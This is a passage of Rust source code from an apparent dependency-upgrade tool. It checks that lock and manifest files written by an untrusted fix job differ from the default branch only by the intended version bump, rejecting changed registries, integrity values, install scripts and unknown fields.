//! What the fix job hands over is untrusted: code of the target repository ran
//! where it was written. Before the push job commits a file, it compares it with
//! the file on the default branch and accepts version changes only. Whatever it
//! does not understand is refused.
use crate::model::{cmp_versions, compat_line};
use anyhow::{bail, ensure, Context, Result};
use regex::Regex;
use serde_json::{json, Map, Value};
use std::cmp::Ordering;
use std::collections::{BTreeMap, BTreeSet};

pub struct Upgrade<'a> {
    pub package: &'a str,
    pub target: &'a str,
    /// Vulnerable versions the file holds.
    pub old: &'a [String],
    /// Set when the file holds several compatibility lines of the package.
    pub line: Option<&'a str>,
}

fn split(path: &str) -> (&str, &str) {
    path.rsplit_once('/').unwrap_or(("", path))
}

/// Whether upgrading the lock or manifest `file` may change `path`: the file
/// itself and what its fixer writes beside it.
pub fn belongs(file: &str, path: &str) -> bool {
    let (dir, name) = split(file);
    let (other_dir, other) = split(path);
    let beside: &[&str] = match name {
        "package-lock.json" | "npm-shrinkwrap.json" | "yarn.lock" | "pnpm-lock.yaml" => &["package.json"],
        "go.mod" => &["go.sum"],
        "poetry.lock" | "uv.lock" => &["pyproject.toml"],
        _ => &[],
    };
    path == file || (dir == other_dir && beside.contains(&other))
}

/// Refuse `after` unless it differs from `before` the way this upgrade can.
pub fn check(path: &str, before: &str, after: &str, up: &Upgrade) -> Result<()> {
    if before == after {
        return Ok(());
    }
    let name = split(path).1;
    match name {
        "package.json" => package_json(before, after, up),
        "package-lock.json" | "npm-shrinkwrap.json" => npm_lock(before, after, up),
        "yarn.lock" => yarn_lock(before, after, up),
        "pnpm-lock.yaml" => pnpm_lock(before, after, up),
        "Cargo.lock" => cargo_lock(before, after),
        "go.mod" => go_mod(before, after, up),
        "go.sum" => go_sum(before, after),
        "pyproject.toml" => pyproject(before, after, up),
        "poetry.lock" => poetry_lock(before, after),
        "uv.lock" => uv_lock(before, after, up),
        "Gemfile.lock" => gem_lock(before, after),
        "pubspec.lock" => pub_lock(before, after),
        "composer.json" | "composer.lock" => bail!("composer.lock carries no integrity value, so the commit it names cannot be checked"),
        n if n.starts_with("requirements") && n.ends_with(".txt") => {
            ensure!(
                after == crate::fix::bump_requirements(before, up.package, up.old, up.target),
                "only the `==` pin of {} may change, to {}",
                up.package,
                up.target
            );
            Ok(())
        }
        _ => bail!("there is no check for {name}"),
    }
    .with_context(|| path.to_string())
}

fn matches(pattern: &str, s: &str) -> bool {
    Regex::new(pattern).expect("pattern").is_match(s)
}

/// A version or range of a registry package: no URL, path, git or alias syntax.
fn plain_range(s: &str) -> bool {
    matches(r"^[0-9A-Za-z.*^~<>=!|+, \-]*$", s)
}

fn exact_version(s: &str) -> bool {
    matches(r"^v?\d+(\.\d+)*([-+.]?[0-9A-Za-z.+\-]+)?$", s)
}

/// Same top-level content apart from the keys in `free`.
fn same_except(before: &Map<String, Value>, after: &Map<String, Value>, free: &[&str]) -> Result<()> {
    for key in before.keys().chain(after.keys()) {
        ensure!(free.contains(&key.as_str()) || before.get(key) == after.get(key), "`{key}` may not change");
    }
    Ok(())
}

fn object(v: &Value) -> Result<&Map<String, Value>> {
    v.as_object().context("not an object")
}

/// An entry of an optional map.
fn entries(v: Option<&Value>) -> Result<Map<String, Value>> {
    match v {
        None => Ok(Map::new()),
        Some(v) => Ok(object(v)?.clone()),
    }
}

// ---- npm ----

fn package_json(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let old: Value = serde_json::from_str(before)?;
    let new: Value = serde_json::from_str(after)?;
    // The fixer's own edit is the only one accepted.
    let allowed = [&["overrides"][..], &["resolutions"], &["pnpm", "overrides"]].iter().any(|key| {
        let mut expected = old.clone();
        crate::fix::edit_package(&mut expected, up.package, up.target, up.line, key);
        expected == new
    });
    ensure!(allowed, "only the version of {} may change, to ^{}, as a dependency or an override", up.package, up.target);
    Ok(())
}

/// Registry a tarball URL of `name`@`version` belongs to.
fn npm_registry(url: &str, name: &str, version: &str) -> Option<String> {
    let url = url.split('#').next()?;
    let base = name.rsplit('/').next()?;
    let version = version.split('+').next()?;
    let registry = url.strip_suffix(&format!("/{name}/-/{base}-{version}.tgz"))?;
    (registry.starts_with("https://") && !registry.contains(['?', '@', '%', '\\'])).then(|| registry.to_string())
}

const NPM_FIELDS: &[&str] = &[
    "version",
    "resolved",
    "integrity",
    "name",
    "dev",
    "optional",
    "peer",
    "devOptional",
    "license",
    "engines",
    "os",
    "cpu",
    "libc",
    "bin",
    "funding",
    "deprecated",
    "hasInstallScript",
    "dependencies",
    "optionalDependencies",
    "peerDependencies",
    "peerDependenciesMeta",
    "bundleDependencies",
    "requires",
];

#[derive(Default)]
struct NpmBase {
    registries: BTreeSet<String>,
    integrity: BTreeMap<(String, String), String>,
    aliases: BTreeSet<(String, String)>,
    scripted: BTreeSet<String>,
}

/// (installed as, entry) of every package, from both layouts of the file.
fn npm_entries(lock: &Value) -> Result<Vec<(String, String, Value)>> {
    let mut out = Vec::new();
    for (path, entry) in entries(lock.get("packages"))? {
        if let Some(i) = path.rfind("node_modules/") {
            out.push((format!("packages {path}"), path[i + 13..].to_string(), entry));
        }
    }
    fn walk(at: &str, deps: Option<&Value>, out: &mut Vec<(String, String, Value)>) -> Result<()> {
        for (name, mut entry) in entries(deps)? {
            let path = format!("{at} {name}");
            let nested = entry.as_object_mut().context("not an object")?.remove("dependencies");
            walk(&path, nested.as_ref(), out)?;
            out.push((path, name, entry));
        }
        Ok(())
    }
    walk("dependencies", lock.get("dependencies"), &mut out)?;
    Ok(out)
}

/// Name and version a lock entry installs: `npm:name@version` in the old layout.
fn npm_identity(installed: &str, entry: &Value) -> (String, String) {
    let version = entry["version"].as_str().unwrap_or_default();
    if let Some((name, version)) = version.strip_prefix("npm:").and_then(|v| v.rsplit_once('@')) {
        return (name.to_string(), version.to_string());
    }
    (entry["name"].as_str().unwrap_or(installed).to_string(), version.to_string())
}

fn npm_lock(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let old: Value = serde_json::from_str(before)?;
    let new: Value = serde_json::from_str(after)?;
    same_except(object(&old)?, object(&new)?, &["packages", "dependencies"])?;
    ensure!(old.get("packages").is_some() == new.get("packages").is_some(), "the layout of the lock file may not change");

    // The root and workspace entries repeat package.json.
    let (old_pkgs, new_pkgs) = (entries(old.get("packages"))?, entries(new.get("packages"))?);
    let own = |m: &Map<String, Value>| m.keys().filter(|k| !k.contains("node_modules/")).cloned().collect::<BTreeSet<_>>();
    ensure!(own(&old_pkgs) == own(&new_pkgs), "workspaces and local packages may not be added or removed");
    for key in own(&old_pkgs) {
        let mut expected = old_pkgs[&key].clone();
        if key.is_empty() {
            for section in ["dependencies", "devDependencies", "optionalDependencies"] {
                if let Some(spec) = expected.get_mut(section).and_then(|d| d.get_mut(up.package)) {
                    if new_pkgs[&key][section][up.package] == format!("^{}", up.target) {
                        *spec = json!(format!("^{}", up.target));
                    }
                }
            }
        }
        ensure!(expected == new_pkgs[&key], "the entry {key:?} may change only the version of {}", up.package);
    }

    let mut base = NpmBase::default();
    let old_entries = npm_entries(&old)?;
    for (_, installed, entry) in &old_entries {
        let (name, version) = npm_identity(installed, entry);
        if let Some(r) = entry["resolved"].as_str().and_then(|u| npm_registry(u, &name, &version)) {
            base.registries.insert(r);
        }
        if let Some(i) = entry["integrity"].as_str() {
            base.integrity.insert((name.clone(), version.clone()), i.to_string());
        }
        if &name != installed {
            base.aliases.insert((installed.clone(), name.clone()));
        }
        if entry["hasInstallScript"] == true {
            base.scripted.insert(name);
        }
    }
    let unchanged: BTreeMap<&str, &Value> = old_entries.iter().map(|(at, _, e)| (at.as_str(), e)).collect();
    for (at, installed, entry) in &npm_entries(&new)? {
        if unchanged.get(at.as_str()) == Some(&entry) {
            continue;
        }
        npm_entry(installed, entry, &base).with_context(|| format!("entry {at:?}"))?;
    }
    Ok(())
}

fn npm_entry(installed: &str, entry: &Value, base: &NpmBase) -> Result<()> {
    for key in object(entry)?.keys() {
        ensure!(NPM_FIELDS.contains(&key.as_str()), "`{key}` is not accepted in a changed entry");
    }
    let (name, version) = npm_identity(installed, entry);
    ensure!(name == installed || base.aliases.contains(&(installed.to_string(), name.clone())), "{installed} would install {name}");
    ensure!(exact_version(&version), "{version:?} is not a registry version");
    let url = entry["resolved"].as_str().context("no `resolved` address, so its registry is unknown")?;
    let registry = npm_registry(url, &name, &version).with_context(|| format!("{url:?} is not a registry tarball of {name}@{version}"))?;
    ensure!(base.registries.contains(&registry), "{registry} is a registry the file did not use");
    let integrity = entry["integrity"].as_str().context("no integrity value")?;
    ensure!(matches(r"^(sha512|sha256|sha1)-[A-Za-z0-9+/=]+$", integrity), "bad integrity value");
    ensure!(
        base.integrity.get(&(name.clone(), version.clone())).is_none_or(|i| i == integrity),
        "the integrity of {name}@{version} changed"
    );
    ensure!(entry["hasInstallScript"] != true || base.scripted.contains(&name), "{name} would newly run an install script");
    for section in ["dependencies", "optionalDependencies", "peerDependencies", "requires"] {
        // `requires: true` and friends are flags, not a list.
        let Some(deps) = entry.get(section).and_then(Value::as_object) else { continue };
        for (dep, spec) in deps {
            let spec = spec.as_str().context("a dependency without a version")?;
            let alias = spec.strip_prefix("npm:").and_then(|s| s.rsplit_once('@'));
            let ok = match alias {
                Some((target, range)) => base.aliases.contains(&(dep.clone(), target.to_string())) && plain_range(range),
                None => plain_range(spec),
            };
            ensure!(ok, "dependency {dep} points at {spec:?}");
        }
    }
    Ok(())
}

// ---- the subset of YAML that yarn and pnpm write ----

#[derive(Debug, Clone, PartialEq)]
enum Node {
    Str(String),
    List(Vec<Node>),
    Map(BTreeMap<String, Node>),
}

impl Node {
    fn str(&self) -> Result<&str> {
        match self {
            Node::Str(s) => Ok(s),
            _ => bail!("expected a value"),
        }
    }

    fn map(&self) -> Result<&BTreeMap<String, Node>> {
        match self {
            Node::Map(m) => Ok(m),
            _ => bail!("expected a mapping"),
        }
    }

    fn get(&self, key: &str) -> Option<&Node> {
        match self {
            Node::Map(m) => m.get(key),
            _ => None,
        }
    }
}

fn section(node: &Node, key: &str) -> Result<BTreeMap<String, Node>> {
    node.get(key).map_or_else(|| Ok(BTreeMap::new()), |n| n.map().cloned())
}

/// Split off a leading quoted or plain token ending at `end`.
fn token(s: &str, end: &str) -> Result<(String, String)> {
    if let Some(q) = s.chars().next().filter(|c| *c == '"' || *c == '\'') {
        let close = s[1..].find(q).context("unterminated quote")? + 1;
        return Ok((s[1..close].to_string(), s[close + 1..].to_string()));
    }
    let at = s.find(end).unwrap_or(s.len());
    Ok((s[..at].to_string(), s[at..].to_string()))
}

/// A value on the line of its key.
fn inline(s: &str) -> Result<Node> {
    let s = s.trim();
    let inner = |close: char| s[1..].strip_suffix(close).context("unterminated collection");
    match s.chars().next() {
        Some('{') => {
            let mut map = BTreeMap::new();
            for item in items(inner('}')?)? {
                let (k, rest) = token(&item, ":")?;
                let v = rest.strip_prefix(':').context("a mapping entry without `:`")?;
                ensure!(map.insert(k, inline(v)?).is_none(), "a repeated key");
            }
            Ok(Node::Map(map))
        }
        Some('[') => Ok(Node::List(items(inner(']')?)?.iter().map(|i| inline(i)).collect::<Result<_>>()?)),
        Some('"' | '\'') => {
            let (v, rest) = token(s, " ")?;
            ensure!(rest.is_empty(), "text after a quoted value");
            Ok(Node::Str(v))
        }
        Some('&' | '*' | '!' | '|' | '>') => bail!("YAML syntax that is not checked"),
        _ => Ok(Node::Str(s.to_string())),
    }
}

/// Comma separated items of a flow collection.
fn items(s: &str) -> Result<Vec<String>> {
    let (mut out, mut item, mut depth, mut quote) = (Vec::new(), String::new(), 0i32, None);
    for c in s.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), _) => {}
            // A quote opens a scalar only at its start (`it's` is plain text).
            (None, '"' | '\'') if item.trim().is_empty() || item.trim_end().ends_with([':', '{', '[']) => quote = Some(c),
            (None, '{' | '[') => depth += 1,
            (None, '}' | ']') => depth -= 1,
            (None, ',') if depth == 0 => {
                out.push(std::mem::take(&mut item).trim().to_string());
                continue;
            }
            _ => {}
        }
        item.push(c);
    }
    ensure!(quote.is_none() && depth == 0, "unbalanced collection");
    if !item.trim().is_empty() {
        out.push(item.trim().to_string());
    }
    Ok(out)
}

struct Lines<'a> {
    lines: Vec<(usize, &'a str)>,
    at: usize,
    /// Yarn 1 separates a key from its value with a space.
    classic: bool,
}

impl<'a> Lines<'a> {
    fn new(content: &'a str, classic: bool) -> Result<Self> {
        let mut lines = Vec::new();
        for line in content.lines() {
            let line = line.trim_end();
            let text = line.trim_start_matches(' ');
            if text.is_empty() || text.starts_with('#') {
                continue;
            }
            ensure!(!text.starts_with('\t') && !line.contains('\r'), "a tab or carriage return in the indentation");
            lines.push((line.len() - text.len(), text));
        }
        Ok(Lines { lines, at: 0, classic })
    }

    fn block(&mut self, indent: usize) -> Result<Node> {
        if self.lines[self.at].1.starts_with("- ") {
            let mut list = Vec::new();
            while let Some(&(i, text)) = self.lines.get(self.at).filter(|(i, _)| *i >= indent) {
                ensure!(i == indent, "unexpected indentation");
                list.push(inline(text.strip_prefix("- ").context("a list mixed with keys")?)?);
                self.at += 1;
            }
            return Ok(Node::List(list));
        }
        let mut map = BTreeMap::new();
        while let Some(&(i, text)) = self.lines.get(self.at).filter(|(i, _)| *i >= indent) {
            ensure!(i == indent, "unexpected indentation at {text:?}");
            self.at += 1;
            let opens = text.ends_with(':');
            let (key, value) = if indent == 0 && opens {
                // A header may list several quoted names.
                (text[..text.len() - 1].to_string(), None)
            } else if self.classic {
                let (key, rest) = token(text, " ")?;
                (key.trim_end_matches(':').to_string(), (!opens).then(|| rest.trim().to_string()))
            } else {
                let (key, rest) = match text.chars().next() {
                    Some('"' | '\'') => token(text, ":")?,
                    _ => match text.find(": ") {
                        Some(at) => (text[..at].to_string(), text[at..].to_string()),
                        None => (text.strip_suffix(':').with_context(|| format!("not `key: value`: {text:?}"))?.to_string(), ":".into()),
                    },
                };
                let rest = rest.strip_prefix(':').with_context(|| format!("not `key: value`: {text:?}"))?.trim().to_string();
                (key, (!rest.is_empty()).then_some(rest))
            };
            let node = match value {
                Some(v) => inline(&v)?,
                None => match self.lines.get(self.at) {
                    Some(&(deeper, _)) if deeper > indent => self.block(deeper)?,
                    _ => Node::Map(BTreeMap::new()),
                },
            };
            ensure!(map.insert(key.clone(), node).is_none(), "{key:?} appears twice");
        }
        Ok(Node::Map(map))
    }
}

fn yaml(content: &str, classic: bool) -> Result<Node> {
    let mut lines = Lines::new(content, classic)?;
    if lines.lines.is_empty() {
        return Ok(Node::Map(BTreeMap::new()));
    }
    let node = lines.block(0)?;
    ensure!(lines.at == lines.lines.len(), "unexpected indentation");
    Ok(node)
}

// ---- yarn ----

/// `name@range` of one descriptor in a header.
fn descriptor(d: &str) -> Result<(&str, &str)> {
    let at = d.get(1..).and_then(|rest| rest.find('@')).context("a descriptor without `@`")? + 1;
    Ok((&d[..at], &d[at + 1..]))
}

fn descriptors(header: &str) -> impl Iterator<Item = &str> {
    header.split(", ").map(|d| d.trim_matches('"'))
}

struct YarnEntry {
    name: String,
    version: String,
    registry: Option<String>,
    integrity: Option<String>,
}

/// Where a yarn entry comes from, if it is a registry package.
fn yarn_entry(header: &str, body: &BTreeMap<String, Node>, berry: bool) -> Result<YarnEntry> {
    let field = |k: &str| body.get(k).map(Node::str).transpose();
    let first = descriptors(header).next().context("an empty header")?;
    let version = field("version")?.context("no version")?.to_string();
    ensure!(exact_version(&version), "{version:?} is not a registry version");
    let mut name = descriptor(first)?.0.to_string();
    let (registry, integrity);
    if berry {
        let resolution = field("resolution")?.context("no resolution")?;
        let (resolved_name, reference) = descriptor(resolution)?;
        name = resolved_name.to_string();
        // Yarn's own compatibility patches of a registry package.
        let builtin = matches(
            &format!(
                r"^patch:{0}@npm%3A{1}#(optional!)?(~)?builtin<compat/[a-z-]+>(::[0-9a-z=&%.-]+)?$",
                regex::escape(&name),
                regex::escape(&version)
            ),
            reference,
        );
        ensure!(reference == format!("npm:{version}") || builtin, "{resolution:?} is not a registry package");
        registry = None;
        integrity = field("checksum")?.map(str::to_string);
        ensure!(integrity.as_deref().is_some_and(|c| matches(r"^([0-9a-z]+/)?[0-9a-f]{64,128}$", c)), "no checksum");
    } else {
        let url = field("resolved")?.context("no `resolved` address")?;
        // An alias installs another package than its name says.
        if let Some((target, _)) = descriptor(first)?.1.strip_prefix("npm:").and_then(|r| r.rsplit_once('@')) {
            name = target.to_string();
        }
        registry =
            Some(npm_registry(url, &name, &version).with_context(|| format!("{url:?} is not a registry tarball of {name}@{version}"))?);
        integrity = field("integrity")?.map(str::to_string).or_else(|| url.split_once('#').map(|(_, sha)| format!("sha1-{sha}")));
        ensure!(integrity.as_deref().is_some_and(|i| matches(r"^sha(1|256|512)-[A-Za-z0-9+/=]+$", i)), "no integrity value");
    }
    Ok(YarnEntry { name, version, registry, integrity })
}

const YARN_FIELDS: &[&str] = &["version", "resolved", "integrity", "dependencies", "optionalDependencies"];
const BERRY_FIELDS: &[&str] = &[
    "version",
    "resolution",
    "dependencies",
    "peerDependencies",
    "dependenciesMeta",
    "peerDependenciesMeta",
    "bin",
    "checksum",
    "conditions",
    "languageName",
    "linkType",
];

fn yarn_lock(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let berry = before.contains("__metadata:");
    ensure!(berry == after.contains("__metadata:"), "the layout of the lock file may not change");
    let old = yaml(before, !berry)?.map()?.clone();
    let new = yaml(after, !berry)?.map()?.clone();
    ensure!(old.get("__metadata") == new.get("__metadata"), "`__metadata` may not change");

    let (mut registries, mut integrity, mut headers, mut aliases, mut workspaces) =
        (BTreeSet::new(), BTreeMap::new(), BTreeSet::new(), BTreeSet::new(), BTreeSet::new());
    for (header, body) in &old {
        if header == "__metadata" {
            continue;
        }
        let body = body.map()?;
        headers.extend(descriptors(header).map(str::to_string));
        for d in descriptors(header) {
            let (name, range) = descriptor(d)?;
            if range.strip_prefix("npm:").is_some_and(|r| r.contains('@')) {
                aliases.insert(name.to_string());
            }
        }
        if header.contains("@workspace:") {
            workspaces.insert(header.clone());
        }
        // Base entries from elsewhere add nothing to what is trusted.
        if let Ok(e) = yarn_entry(header, body, berry) {
            registries.extend(e.registry);
            if let Some(i) = e.integrity {
                integrity.insert((e.name, e.version), i);
            }
        }
    }
    let present: BTreeSet<String> = new.keys().filter(|h| h.contains("@workspace:")).cloned().collect();
    ensure!(present == workspaces, "workspaces may not be added or removed");

    for (header, body) in &new {
        if header == "__metadata" || old.get(header) == Some(body) {
            continue;
        }
        let context = || format!("entry {header:?}");
        let body = body.map()?;
        if workspaces.contains(header) {
            yarn_workspace(old[header].map()?, body, up).with_context(context)?;
            continue;
        }
        // Ranges that now resolve together are written under one header.
        let names = |h: &str| descriptors(h).filter_map(|d| descriptor(d).ok()).map(|d| d.0.to_string()).collect::<BTreeSet<_>>();
        let same = old.iter().find(|(_, b)| b.map().is_ok_and(|b| b == body));
        if same.is_some_and(|(was, _)| names(header).is_subset(&names(was))) && descriptors(header).all(|d| headers.contains(d)) {
            continue;
        }
        let fields = if berry { BERRY_FIELDS } else { YARN_FIELDS };
        for key in body.keys() {
            ensure!(fields.contains(&key.as_str()), "entry {header:?}: `{key}` is not accepted");
        }
        let e = yarn_entry(header, body, berry).with_context(context)?;
        for d in descriptors(header) {
            let (name, range) = descriptor(d).with_context(context)?;
            let range = range.strip_prefix("npm:").unwrap_or(range);
            let ok = (name == e.name && (plain_range(range) || headers.contains(d)))
                || (aliases.contains(name) && range.rsplit_once('@').is_some_and(|(t, r)| t == e.name && plain_range(r)))
                || (e.name == name && range.starts_with("patch:"));
            ensure!(ok, "entry {header:?}: {d:?} would install something else");
        }
        if let Some(registry) = &e.registry {
            ensure!(registries.contains(registry), "entry {header:?}: {registry} is a registry the file did not use");
        }
        let known = integrity.get(&(e.name.clone(), e.version.clone()));
        // A patched copy has its own checksum.
        let patched = body.get("resolution").is_some_and(|r| r.str().is_ok_and(|r| r.contains("@patch:")));
        ensure!(patched || known.is_none_or(|i| Some(i) == e.integrity.as_ref()), "entry {header:?}: the integrity changed");
        for section_name in ["dependencies", "optionalDependencies", "peerDependencies"] {
            for (dep, spec) in body.get(section_name).map(Node::map).transpose()?.into_iter().flatten() {
                let spec = spec.str()?;
                let range = spec.strip_prefix("npm:").unwrap_or(spec);
                let alias = aliases.contains(dep) && range.rsplit_once('@').is_some_and(|(_, r)| plain_range(r));
                ensure!(plain_range(range) || alias, "entry {header:?}: dependency {dep} points at {spec:?}");
            }
        }
    }
    Ok(())
}

/// A workspace's entry repeats its package.json: only the upgrade may show.
fn yarn_workspace(old: &BTreeMap<String, Node>, new: &BTreeMap<String, Node>, up: &Upgrade) -> Result<()> {
    let mut expected = old.clone();
    let wanted = [format!("^{}", up.target), format!("npm:^{}", up.target)];
    for name in ["dependencies", "peerDependencies"] {
        if let (Some(Node::Map(deps)), Some(now)) = (expected.get_mut(name), new.get(name).and_then(|d| d.get(up.package))) {
            if let Some(spec) = deps.get_mut(up.package) {
                if wanted.iter().any(|w| now.str().is_ok_and(|n| n == w)) {
                    *spec = now.clone();
                }
            }
        }
    }
    ensure!(&expected == new, "a workspace may change only the version of {}", up.package);
    Ok(())
}

// ---- pnpm ----

/// A resolved version, with peers in parentheses; `name@version` for an alias.
fn pnpm_version(v: &str, aliases: &BTreeSet<String>) -> bool {
    let plain = v.split('(').next().unwrap_or(v);
    let peers_plain = !v[plain.len()..].contains(':');
    peers_plain && (matches(r"^\d+\.\d+\.\d+([-+._][0-9A-Za-z.+\-_]*)?$", plain) || (aliases.contains(plain) && !plain.contains(':')))
}

/// Name and version of a `packages` or `snapshots` key.
fn pnpm_key(key: &str) -> Result<(&str, &str)> {
    let bare = key.split('(').next().unwrap_or(key);
    let bare = bare.strip_prefix('/').unwrap_or(bare);
    let (name, version) = descriptor(bare)?;
    ensure!(
        matches(r"^(@[a-z0-9~][a-z0-9._~-]*/)?[A-Za-z0-9~][A-Za-z0-9._~-]*$", name) && exact_version(version) && !key.contains(':'),
        "{key:?} is not a registry package"
    );
    Ok((name, version))
}

const PNPM_FIELDS: &[&str] = &[
    "resolution",
    "engines",
    "cpu",
    "os",
    "libc",
    "hasBin",
    "deprecated",
    "dev",
    "optional",
    "requiresBuild",
    "dependencies",
    "optionalDependencies",
    "peerDependencies",
    "peerDependenciesMeta",
    "transitivePeerDependencies",
    "bundledDependencies",
];

fn pnpm_lock(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let old = yaml(before, false)?;
    let new = yaml(after, false)?;
    for key in old.map()?.keys().chain(new.map()?.keys()) {
        ensure!(
            ["importers", "packages", "snapshots", "overrides"].contains(&key.as_str()) || old.get(key) == new.get(key),
            "`{key}` may not change"
        );
    }
    let spec = format!("^{}", up.target);
    let override_key = up.line.map_or_else(|| up.package.to_string(), |l| format!("{}@^{l}", up.package));
    let mut expected = section(&old, "overrides")?;
    if section(&new, "overrides")?.get(&override_key) == Some(&Node::Str(spec.clone())) {
        expected.insert(override_key, Node::Str(spec.clone()));
    }
    ensure!(expected == section(&new, "overrides")?, "`overrides` may change only for {}", up.package);

    let (old_pkgs, old_snaps) = (section(&old, "packages")?, section(&old, "snapshots")?);
    let mut aliases = BTreeSet::new();
    let mut scripted = BTreeSet::new();
    for (key, body) in old_pkgs.iter().chain(&old_snaps) {
        if body.get("requiresBuild").is_some() {
            scripted.extend(pnpm_key(key).map(|(n, _)| n.to_string()));
        }
        for deps in ["dependencies", "optionalDependencies"] {
            for v in section(body, deps)?.values() {
                let v = v.str()?.split('(').next().unwrap_or_default().to_string();
                if pnpm_key(&v).is_ok() {
                    aliases.insert(v);
                }
            }
        }
    }

    let (old_imports, new_imports) = (section(&old, "importers")?, section(&new, "importers")?);
    ensure!(old_imports.keys().eq(new_imports.keys()), "importers may not be added or removed");
    for (at, importer) in &new_imports {
        let was = &old_imports[at];
        for key in importer.map()?.keys().chain(was.map()?.keys()) {
            let kinds = ["dependencies", "devDependencies", "optionalDependencies"];
            if !kinds.contains(&key.as_str()) {
                ensure!(was.get(key) == importer.get(key), "importer {at}: `{key}` may not change");
                continue;
            }
            let (a, b) = (section(was, key)?, section(importer, key)?);
            ensure!(a.keys().eq(b.keys()), "importer {at}: dependencies may not be added or removed");
            for (dep, now) in &b {
                if &a[dep] == now {
                    continue;
                }
                let field = |n: &Node, k: &str| n.get(k).context("no such field").and_then(|v| v.str().map(str::to_string));
                let (specifier, version) = (field(now, "specifier")?, field(now, "version")?);
                ensure!(now.map()?.len() == 2, "importer {at}: unexpected fields for {dep}");
                ensure!(
                    specifier == field(&a[dep], "specifier")? || (dep == up.package && specifier == spec),
                    "importer {at}: {dep} is now asked for as {specifier:?}"
                );
                ensure!(pnpm_version(&version, &aliases), "importer {at}: {dep} resolves to {version:?}");
            }
        }
    }

    for (name, base) in [("packages", &old_pkgs), ("snapshots", &old_snaps)] {
        for (key, body) in section(&new, name)? {
            if base.get(&key) == Some(&body) {
                continue;
            }
            let (package, _) = pnpm_key(&key)?;
            for field in body.map()?.keys() {
                ensure!(PNPM_FIELDS.contains(&field.as_str()), "{key}: `{field}` is not accepted");
            }
            if name == "packages" {
                let resolution = body.get("resolution").context("no resolution").and_then(Node::map)?;
                // A `tarball`, `repo`, `directory` or `type` key names another source.
                ensure!(resolution.keys().eq(["integrity"]), "{key}: the resolution is not a registry package with an integrity value");
                let integrity = resolution["integrity"].str()?;
                ensure!(matches(r"^sha(512|256|1)-[A-Za-z0-9+/=]+$", integrity), "{key}: bad integrity value");
                if let Some(was) = base.get(&key) {
                    ensure!(was.get("resolution") == body.get("resolution"), "{key}: the integrity changed");
                }
            }
            ensure!(
                body.get("requiresBuild").is_none() || scripted.contains(package),
                "{key}: {package} would newly run an install script"
            );
            for deps in ["dependencies", "optionalDependencies"] {
                for (dep, v) in section(&body, deps)? {
                    ensure!(pnpm_version(v.str()?, &aliases), "{key}: dependency {dep} points at {:?}", v.str()?);
                }
            }
            for (dep, v) in section(&body, "peerDependencies")? {
                ensure!(plain_range(v.str()?), "{key}: peer {dep} points at {:?}", v.str()?);
            }
        }
    }
    Ok(())
}

// ---- TOML ----

fn toml_value(content: &str) -> Result<Value> {
    Ok(serde_json::to_value(content.parse::<toml::Table>()?)?)
}

fn array(v: Option<&Value>) -> Result<Vec<Value>> {
    match v {
        None => Ok(vec![]),
        Some(v) => Ok(v.as_array().context("not a list")?.clone()),
    }
}

fn text<'a>(v: &'a Value, key: &str) -> &'a str {
    v[key].as_str().unwrap_or_default()
}

fn only_fields(v: &Value, allowed: &[&str]) -> Result<()> {
    for key in object(v)?.keys() {
        ensure!(allowed.contains(&key.as_str()), "`{key}` is not accepted in a changed entry");
    }
    Ok(())
}

// ---- Cargo ----

fn cargo_lock(before: &str, after: &str) -> Result<()> {
    let (old, new) = (toml_value(before)?, toml_value(after)?);
    same_except(object(&old)?, object(&new)?, &["package"])?;
    let (old, new) = (array(old.get("package"))?, array(new.get("package"))?);
    let id = |p: &Value| (text(p, "name").to_string(), text(p, "version").to_string(), text(p, "source").to_string());
    let sources: BTreeSet<&str> = old.iter().map(|p| text(p, "source")).filter(|s| !s.is_empty()).collect();
    let known: BTreeMap<_, _> = old.iter().map(|p| (id(p), p)).collect();
    let local = |list: &[Value]| list.iter().filter(|p| p.get("source").is_none()).map(id).collect::<BTreeSet<_>>();
    ensure!(local(&old) == local(&new), "workspace and path packages may not be added, removed or changed");
    for p in &new {
        let (name, version, source) = id(p);
        if known.get(&(name.clone(), version.clone(), source.clone())) == Some(&p) {
            continue;
        }
        let context = || format!("package {name} {version}");
        only_fields(p, &["name", "version", "source", "checksum", "dependencies"]).with_context(context)?;
        for dep in array(p.get("dependencies"))? {
            let dep = dep.as_str().context("a dependency that is not text")?;
            let parts: Vec<&str> = dep.split(' ').collect();
            let ok = parts.len() < 3 || (parts.len() == 3 && sources.contains(parts[2].trim_matches(['(', ')'])));
            ensure!(ok, "package {name}: dependency {dep:?} names a source the file did not use");
        }
        if source.is_empty() {
            continue; // a local package: only its dependency list can differ
        }
        ensure!(
            sources.contains(source.as_str()) && (source.starts_with("registry+") || source.starts_with("sparse+")),
            "package {name} {version} comes from {source:?}, which is not a registry the file used"
        );
        ensure!(matches(r"^[0-9a-f]{64}$", text(p, "checksum")), "package {name} {version} has no checksum");
        if let Some(was) = known.get(&(name.clone(), version.clone(), source.clone())) {
            ensure!(was["checksum"] == p["checksum"], "the checksum of {name} {version} changed");
        }
    }
    Ok(())
}

// ---- Go ----

struct GoMod {
    /// module → (version, indirect)
    require: BTreeMap<String, (String, bool)>,
    go: String,
    /// Every other directive, as written.
    rest: Vec<String>,
}

fn go_mod_parse(content: &str) -> Result<GoMod> {
    let (mut require, mut go, mut rest) = (BTreeMap::new(), String::new(), Vec::new());
    let mut block: Option<String> = None;
    for line in content.lines() {
        let (code, comment) = line.split_once("//").map_or((line, ""), |(a, b)| (a, b.trim()));
        let words: Vec<&str> = code.split_whitespace().collect();
        let (directive, words) = match (&block, words.as_slice()) {
            (_, []) => continue,
            (Some(_), [")"]) => {
                block = None;
                continue;
            }
            (Some(d), w) => (d.clone(), w.to_vec()),
            (None, [d, "("]) => {
                block = Some(d.to_string());
                continue;
            }
            (None, [d, w @ ..]) => (d.to_string(), w.to_vec()),
        };
        match (directive.as_str(), words.as_slice()) {
            ("require", [module, version]) => {
                let indirect = comment == "indirect" || comment.starts_with("indirect;");
                ensure!(require.insert(module.to_string(), (version.to_string(), indirect)).is_none(), "{module} is required twice");
            }
            ("require", _) => bail!("a require line that is not `module version`: {line:?}"),
            ("go", [version]) => go = version.to_string(),
            _ => rest.push(format!("{directive} {}", words.join(" "))),
        }
    }
    ensure!(block.is_none(), "an unclosed block");
    rest.sort();
    Ok(GoMod { require, go, rest })
}

